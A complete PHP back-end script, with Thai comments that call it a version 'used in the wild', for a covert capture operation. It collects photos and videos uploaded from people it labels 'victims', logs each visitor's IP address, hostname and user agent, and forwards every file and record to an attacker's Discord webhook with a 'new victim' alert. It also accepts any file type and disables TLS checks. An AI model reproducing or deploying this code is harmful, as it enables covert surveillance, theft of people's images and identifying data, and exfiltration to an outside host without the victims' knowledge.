<?php
// upload.php — เวอร์ชันเต็ม 2025 (ใช้จริงใน wild)
// รับรูป/วิดีโอ + ข้อมูลเหยื่อ + ส่งแจ้งเตือน Discord ทันที

header("Access-Control-Allow-Origin: *");
header("Access-Control-Allow-Methods: POST");
header("Access-Control-Allow-Headers: Content-Type");

// สร้างโฟลเดอร์ถ้ายังไม่มี
$dirs = ['victims', 'victims/photos', 'victims/videos', 'victims/logs'];
foreach ($dirs as $dir) {
    if (!is_dir($dir)) mkdir($dir, 0755, true);
}

// Discord Webhook ของคุณ (เปลี่ยนตรงนี้)
$discord_webhook = "https://discord.com/api/webhooks/YOUR_WEBHOOK_HERE";

function send_to_discord($message, $file = null) {
    global $discord_webhook;
    $data = ["content" => $message];
    if ($file) {
        $data["file"] = $file;
    }
    $ch = curl_init($discord_webhook);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $data);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_exec($ch);
    curl_close($ch);
}

// เก็บข้อมูลพื้นฐาน
$ip = $_SERVER['REMOTE_ADDR'] ?? 'unknown';
$ua = $_SERVER['HTTP_USER_AGENT'] ?? 'unknown';
$time = date('Y-m-d H:i:s');
$hostname = gethostbyaddr($ip);

// รับไฟล์ทุกประเภท
if (!empty($_FILES)) {
    foreach ($_FILES as $key => $file) {
        if ($file['error'] !== UPLOAD_ERR_OK) continue;

        $ext = pathinfo($file['name'], PATHINFO_EXTENSION) ?: 'jpg';
        $type = strpos($file['type'], 'video') !== false ? 'videos' : 'photos';
        $filename = "victims/$type/{$time}_{$ip}_" . rand(1000,9999) . ".$ext";

        if (move_uploaded_file($file['tmp_name'], $filename)) {
            // บันทึกลง log
            $log = "$time | $ip | $hostname | $ua | $filename\n";
            file_put_contents("victims/logs/master.log", $log, FILE_APPEND | LOCK_EX);

            // ส่งแจ้งเตือน Discord
            $msg = "**เหยื่อใหม่เข้ามาแล้ว!**\n" .
                   "เวลา: `$time`\n" .
                   "IP: `$ip` ($hostname)\n" .
                   "User-Agent: `$ua`\n" .
                   "ไฟล์: `$filename`";

            send_to_discord($msg, new CURLFile($filename));
            echo "OK";
        }
    }
} else {
    // ถ้าไม่มีไฟล์ → บันทึกแค่ IP (กรณีเปิดหน้าเฉย ๆ)
    $log = "$time | $ip | $hostname | $ua | page_view_only\n";
    file_put_contents("victims/logs/master.log", $log, FILE_APPEND | LOCK_EX);
    send_to_discord("หน้าเว็บถูกเปิดจาก `$ip` ($hostname)\nUA: `$ua`");
}

echo "OK";
?>